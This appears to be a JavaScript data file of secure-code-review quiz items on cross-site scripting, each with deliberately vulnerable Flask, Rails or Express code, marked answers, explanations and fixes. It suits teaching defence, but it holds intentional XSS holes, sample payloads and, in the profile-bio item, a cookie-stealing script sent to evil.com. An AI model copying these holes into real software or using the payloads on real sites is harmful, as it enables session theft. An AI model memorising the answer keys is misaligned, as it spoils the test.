const CHALLENGES_D03_SET2 = [
  {
    id: "d03_08",
    day: 3,
    order: 8,
    title: "Search Results Page",
    language: "python",
    difficulty: 1,
    category: "xss",
    code: `from flask import Flask, request, render_template_string

app = Flask(__name__)

@app.route('/search')
def search():
    query = request.args.get('q', '')
    results = perform_search(query)

    html = f"""
    <h2>Search results for: {query}</h2>
    <p>{len(results)} results found</p>
    <ul>
    {"".join(f"<li>{r['title']}</li>" for r in results)}
    </ul>
    """
    return render_template_string(html)`,
    vulnerableLine: 11,
    options: [
      { text: "Reflected XSS via unescaped query parameter in HTML output", correct: true },
      { text: "Server-Side Template Injection via render_template_string", correct: false },
      { text: "SQL Injection in perform_search()", correct: false },
      { text: "No vulnerability — Flask auto-escapes output", correct: false }
    ],
    explanation: "The search query is interpolated directly into an HTML string via f-string before being passed to render_template_string. The user input is never escaped, so <script>alert(1)</script> in the q parameter executes in the browser. Flask's auto-escaping only works with Jinja2 {{ }} syntax in proper templates, not f-strings.",
    inputTrace: "request.args.get('q') -> f-string HTML -> render_template_string() -> browser renders unescaped HTML",
    trap: "You might think Flask auto-escapes all output. But auto-escaping only applies to Jinja2 template variables ({{ var }}). When you build HTML with f-strings and pass it to render_template_string, the HTML is already constructed — the template engine treats it as trusted markup.",
    fix: `from flask import Flask, request, render_template_string
from markupsafe import escape

@app.route('/search')
def search():
    query = request.args.get('q', '')
    results = perform_search(query)

    return render_template_string("""
    <h2>Search results for: {{ query }}</h2>
    <p>{{ count }} results found</p>
    <ul>
    {% for r in results %}
        <li>{{ r.title }}</li>
    {% endfor %}
    </ul>
    """, query=query, count=len(results), results=results)`,
    filename: "search_results",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Trivial — paste a script tag into the search box or share a crafted URL. <strong>Business impact:</strong> Session hijacking via cookie theft, phishing overlays on the search page, credential harvesting.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Search for &lt;img src=x onerror=alert(1)&gt; and verify it renders as text, not an image tag.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Never build HTML with f-strings or concatenation. Always use Jinja2 template variables ({{ }}) which auto-escape. SAST rules should flag render_template_string with f-string arguments.</div>`,
  },

  {
    id: "d03_09",
    day: 3,
    order: 9,
    title: "User Profile Bio",
    language: "ruby",
    difficulty: 1,
    category: "xss",
    code: `class ProfilesController < ApplicationController
  before_action :authenticate_user!

  def show
    @user = User.find(params[:id])
  end

  def update
    current_user.update!(profile_params)
    redirect_to profile_path(current_user)
  end

  private

  def profile_params
    params.require(:user).permit(:name, :bio, :website)
  end
end

# show.html.erb
# <div class="profile-bio">
#   <%= raw @user.bio %>
# </div>`,
    vulnerableLine: 22,
    options: [
      { text: "Stored XSS via raw helper rendering unsanitized user bio", correct: true },
      { text: "CSRF vulnerability in the update action", correct: false },
      { text: "Mass Assignment — too many permitted parameters", correct: false },
      { text: "IDOR — viewing any user profile by ID", correct: false }
    ],
    explanation: "The raw helper in the ERB template disables Rails' default HTML escaping. When a user saves <script>document.location='http://evil.com/?c='+document.cookie</script> as their bio, every visitor to that profile page executes the script. This is classic stored XSS.",
    inputTrace: "params[:user][:bio] -> database -> @user.bio -> raw() in ERB -> unescaped HTML in browser",
    trap: "Rails auto-escapes output by default with <%= %>. The raw helper explicitly bypasses this protection. It looks intentional (maybe for rich text), but without sanitization, it's a stored XSS vector.",
    fix: `# show.html.erb — use sanitize helper with allowed tags
# <div class="profile-bio">
#   <%= sanitize @user.bio, tags: %w[p br strong em a ul ol li], attributes: %w[href] %>
# </div>

# Or if plain text only:
# <div class="profile-bio">
#   <%= simple_format(@user.bio) %>
# </div>`,
    filename: "profiles_controller",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Easy — attacker saves malicious HTML in their bio field, every visitor is affected. <strong>Business impact:</strong> Worm-style propagation (each victim's profile can be rewritten), account takeover via session theft, persistent defacement.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Save &lt;img src=x onerror=alert(document.domain)&gt; as bio and check if it fires when viewing the profile.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Never use raw or html_safe on user content. Use Rails sanitize helper with an allowlist of tags. SAST rules should flag raw() and .html_safe with model attributes.</div>`,
  },

  {
    id: "d03_10",
    day: 3,
    order: 10,
    title: "Live Markdown Preview",
    language: "javascript",
    difficulty: 2,
    category: "xss",
    code: `const express = require('express');
const marked = require('marked');
const router = express.Router();

router.post('/api/preview', (req, res) => {
  const { markdown } = req.body;

  const html = marked.parse(markdown);

  res.json({ html });
});

// Client-side rendering:
// fetch('/api/preview', { method: 'POST', body: JSON.stringify({ markdown }) })
//   .then(r => r.json())
//   .then(data => {
//     document.getElementById('preview').innerHTML = data.html;
//   });`,
    vulnerableLine: 8,
    options: [
      { text: "Stored/reflected XSS — Markdown parser allows HTML which is inserted via innerHTML", correct: true },
      { text: "Server-Side Request Forgery via Markdown image links", correct: false },
      { text: "Denial of Service via deeply nested Markdown", correct: false },
      { text: "No vulnerability — Markdown is safe text formatting", correct: false }
    ],
    explanation: "Marked.parse() converts Markdown to HTML but does not sanitize it by default. Markdown allows inline HTML, so an input like <img src=x onerror=alert(1)> passes through unchanged. The client then sets innerHTML with this unsanitized HTML, executing the script. The vulnerability spans both server (no sanitization) and client (innerHTML).",
    inputTrace: "req.body.markdown -> marked.parse() -> JSON response -> innerHTML on client -> script execution",
    trap: "Markdown feels like a safe text format. But Markdown explicitly allows inline HTML — the spec says so. Without sanitization, the Markdown parser faithfully passes through any HTML tags, including script elements and event handlers.",
    fix: `const DOMPurify = require('isomorphic-dompurify');
const marked = require('marked');

router.post('/api/preview', (req, res) => {
  const { markdown } = req.body;

  const rawHtml = marked.parse(markdown);
  const html = DOMPurify.sanitize(rawHtml);

  res.json({ html });
});

// Client-side: still sanitize as defense in depth
// .then(data => {
//   document.getElementById('preview').innerHTML = DOMPurify.sanitize(data.html);
// });`,
    filename: "markdown_preview",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Easy — embed HTML in Markdown input. If previews are shared (collaborative editing), this becomes stored XSS. <strong>Business impact:</strong> Account takeover in collaborative tools, data theft from shared documents.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Send Markdown containing &lt;img src=x onerror=alert(1)&gt; and check if the event handler survives in the preview HTML.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Always sanitize Markdown output with DOMPurify or similar. Configure marked with sanitize options. Never trust innerHTML with user-derived content without sanitization.</div>`,
  },

  {
    id: "d03_11",
    day: 3,
    order: 11,
    title: "Error Page Handler",
    language: "python",
    difficulty: 1,
    category: "xss",
    code: `from flask import Flask, request

app = Flask(__name__)

@app.errorhandler(404)
def page_not_found(e):
    path = request.path
    return f"""
    <!DOCTYPE html>
    <html>
    <body>
        <h1>404 Not Found</h1>
        <p>The page <code>{path}</code> does not exist.</p>
        <p>Please check the URL and try again.</p>
        <a href="/">Return to Home</a>
    </body>
    </html>
    """, 404`,
    vulnerableLine: 13,
    options: [
      { text: "Reflected XSS via URL path rendered in the 404 error page", correct: true },
      { text: "Information Disclosure — reveals internal paths", correct: false },
      { text: "Open Redirect in the home link", correct: false },
      { text: "No vulnerability — 404 pages don't process user input", correct: false }
    ],
    explanation: "The request path is reflected directly into the HTML response without escaping. Visiting /<img src=x onerror=alert(document.cookie)> would execute JavaScript. The URL path is user-controlled input that's being treated as trusted HTML content.",
    inputTrace: "request.path (URL) -> f-string HTML -> response body -> browser renders unescaped HTML",
    trap: "Error pages feel like static content. The 404 handler looks purely informational. But request.path is attacker-controlled — a crafted URL with HTML/JS in the path segment reflects into the page.",
    fix: `from flask import Flask, request
from markupsafe import escape

@app.errorhandler(404)
def page_not_found(e):
    path = escape(request.path)
    return f"""
    <!DOCTYPE html>
    <html>
    <body>
        <h1>404 Not Found</h1>
        <p>The page <code>{path}</code> does not exist.</p>
        <p>Please check the URL and try again.</p>
        <a href="/">Return to Home</a>
    </body>
    </html>
    """, 404`,
    filename: "error_handler",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Trivial — craft a URL with script tags in the path and share it. <strong>Business impact:</strong> Phishing via official-looking error pages, session hijacking, especially dangerous if the domain is trusted by users.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Visit /&lt;script&gt;alert(1)&lt;/script&gt; and verify the script tags appear as text, not executable code.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Always escape user input in error pages. Use markupsafe.escape() or Jinja2 templates. SAST rules should flag request.path in f-string HTML responses.</div>`,
  },

  {
    id: "d03_12",
    day: 3,
    order: 12,
    title: "Admin Notification Builder",
    language: "ruby",
    difficulty: 2,
    category: "xss",
    code: `class NotificationsController < ApplicationController
  before_action :require_admin!

  def create
    message = params[:message]
    target_role = params[:role] || 'all'

    notification = Notification.create!(
      message: message,
      target_role: target_role,
      created_by: current_user.id
    )

    # Broadcast to all connected users
    ActionCable.server.broadcast(
      "notifications_#{target_role}",
      { html: "<div class='notification'>#{message}</div>" }
    )

    render json: { id: notification.id }
  end
end`,
    vulnerableLine: 17,
    options: [
      { text: "Stored XSS via admin-crafted notification broadcast to all users", correct: true },
      { text: "Insecure Direct Object Reference on target_role", correct: false },
      { text: "Missing CSRF protection on the create action", correct: false },
      { text: "No vulnerability — only admins can create notifications", correct: false }
    ],
    explanation: "The admin's message is interpolated into HTML and broadcast to all connected users via ActionCable without escaping. If an admin account is compromised, or a less-trusted admin is malicious, they can inject <script> tags that execute in every user's browser. Even admin input must be sanitized when rendered as HTML for other users.",
    inputTrace: "params[:message] -> string interpolation in HTML -> ActionCable broadcast -> innerHTML in every connected client",
    trap: "Admin-only endpoints create a false sense of security. But admin accounts can be compromised (phishing, credential stuffing), and not all admins are equally trusted. The blast radius is massive — every connected user receives the XSS payload.",
    fix: `class NotificationsController < ApplicationController
  before_action :require_admin!

  def create
    message = params[:message]
    target_role = params[:role] || 'all'

    notification = Notification.create!(
      message: message,
      target_role: target_role,
      created_by: current_user.id
    )

    ActionCable.server.broadcast(
      "notifications_#{ERB::Util.html_escape(target_role)}",
      { html: "<div class='notification'>#{ERB::Util.html_escape(message)}</div>" }
    )

    render json: { id: notification.id }
  end
end`,
    filename: "notifications_controller",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Requires admin access, but payload reaches all users simultaneously via WebSocket. <strong>Business impact:</strong> Mass session hijacking, platform-wide phishing, XSS worm via compromised admin account. One injection hits everyone.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Create a notification with &lt;img src=x onerror=alert(1)&gt; and check if it fires in the receiving client.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Escape all HTML in broadcast messages regardless of the sender's role. Use ERB::Util.html_escape or ActionView::Helpers::SanitizeHelper. Never trust admin input when rendering for other users.</div>`,
  },

  {
    id: "d03_13",
    day: 3,
    order: 13,
    title: "Dynamic Chart Label",
    language: "javascript",
    difficulty: 2,
    category: "xss",
    code: `const express = require('express');
const router = express.Router();

router.get('/dashboard', (req, res) => {
  const timeRange = req.query.range || '7d';
  const chartTitle = req.query.title || 'Revenue';

  const data = getChartData(timeRange);

  res.send(\`
    <!DOCTYPE html>
    <html>
    <head><script src="/chart.js"></script></head>
    <body>
      <div id="chart-container">
        <h3>\${chartTitle}</h3>
        <canvas id="myChart"></canvas>
      </div>
      <script>
        renderChart('myChart', \${JSON.stringify(data)});
      </script>
    </body>
    </html>
  \`);
});

module.exports = router;`,
    vulnerableLine: 16,
    options: [
      { text: "Reflected XSS via chart title parameter injected into HTML", correct: true },
      { text: "Prototype Pollution via JSON.stringify of chart data", correct: false },
      { text: "No vulnerability — the data is properly JSON-serialized", correct: false },
      { text: "SSRF via timeRange parameter", correct: false }
    ],
    explanation: "The chartTitle query parameter is interpolated directly into the HTML template literal without escaping. An attacker can craft a URL like /dashboard?title=<script>alert(1)</script> to inject arbitrary HTML and JavaScript. While the data object is safely serialized with JSON.stringify, the title has no protection.",
    inputTrace: "req.query.title -> template literal -> ${chartTitle} in <h3> tag -> browser renders unescaped HTML",
    trap: "The developer correctly used JSON.stringify for the chart data, showing security awareness. This makes the unescaped title look like an oversight in an otherwise careful implementation. The safe handling of data draws attention away from the unsafe title.",
    fix: `function escapeHtml(str) {
  return str.replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#x27;');
}

router.get('/dashboard', (req, res) => {
  const timeRange = req.query.range || '7d';
  const chartTitle = escapeHtml(req.query.title || 'Revenue');

  const data = getChartData(timeRange);

  res.send(\`
    <!DOCTYPE html>
    <html>
    <head><script src="/chart.js"></script></head>
    <body>
      <div id="chart-container">
        <h3>\${chartTitle}</h3>
        <canvas id="myChart"></canvas>
      </div>
      <script>
        renderChart('myChart', \${JSON.stringify(data)});
      </script>
    </body>
    </html>
  \`);
});`,
    filename: "dashboard_chart",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Trivial — craft a dashboard URL with script tags in the title parameter and share it. <strong>Business impact:</strong> Admin dashboard hijacking, internal tool credential theft, pivot to internal networks if the dashboard is behind a VPN.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Set title=&lt;svg onload=alert(1)&gt; in the URL and verify it renders as escaped text.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Use a template engine with auto-escaping (Handlebars, EJS with &lt;%= %&gt;). Never interpolate user input into raw HTML strings. Set Content-Security-Policy headers to block inline scripts as defense in depth.</div>`,
  },

  {
    id: "d03_14",
    day: 3,
    order: 14,
    title: "URL Redirect Handler",
    language: "python",
    difficulty: 2,
    category: "xss",
    code: `from flask import Flask, request, redirect

app = Flask(__name__)

@app.route('/goto')
def goto():
    url = request.args.get('url', '/')

    # Prevent open redirect to external sites
    if url.startswith('http://') or url.startswith('https://'):
        return redirect('/')

    return redirect(url)

@app.route('/link')
def link():
    url = request.args.get('url', '#')
    label = request.args.get('label', 'Click here')

    return f'<a href="{url}">{label}</a>'`,
    vulnerableLine: 19,
    options: [
      { text: "XSS via javascript: URI scheme in href and unescaped label parameter", correct: true },
      { text: "Open Redirect — the http check is bypassable", correct: false },
      { text: "SSRF via the url parameter", correct: false },
      { text: "No vulnerability — the redirect is properly validated", correct: false }
    ],
    explanation: "The /link endpoint has two XSS vectors. First, the url parameter can contain javascript:alert(document.cookie), which executes when clicked because the redirect handler's protocol check doesn't apply here. Second, the label parameter is injected into HTML without escaping. The redirect handler's validation is irrelevant to the /link endpoint.",
    inputTrace: "req.args.get('url') -> href attribute (javascript: URI), req.args.get('label') -> innerHTML of <a> tag — both unescaped",
    trap: "The /goto endpoint's redirect validation creates a false sense of security for the whole file. You focus on whether the http/https check can be bypassed and miss that /link is a completely separate, unprotected endpoint that uses the same parameter names but has no validation at all.",
    fix: `from markupsafe import escape
import urllib.parse

@app.route('/link')
def link():
    url = request.args.get('url', '#')
    label = request.args.get('label', 'Click here')

    # Only allow safe URL schemes
    parsed = urllib.parse.urlparse(url)
    if parsed.scheme and parsed.scheme not in ('http', 'https', 'mailto'):
        url = '#'

    return f'<a href="{escape(url)}">{escape(label)}</a>'`,
    filename: "redirect_handler",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Easy — craft a link with javascript: URI. Victims click what looks like a legitimate site link. <strong>Business impact:</strong> Credential theft via phishing links that originate from the trusted domain, session hijacking, trust exploitation.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Set url=javascript:alert(1) and verify the href is sanitized. Set label=&lt;img src=x onerror=alert(1)&gt; and verify it renders as text.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Allowlist URL schemes (http, https, mailto only). Always HTML-escape when outputting user input in HTML attributes. Use Content-Security-Policy to block javascript: URIs.</div>`,
  },
];
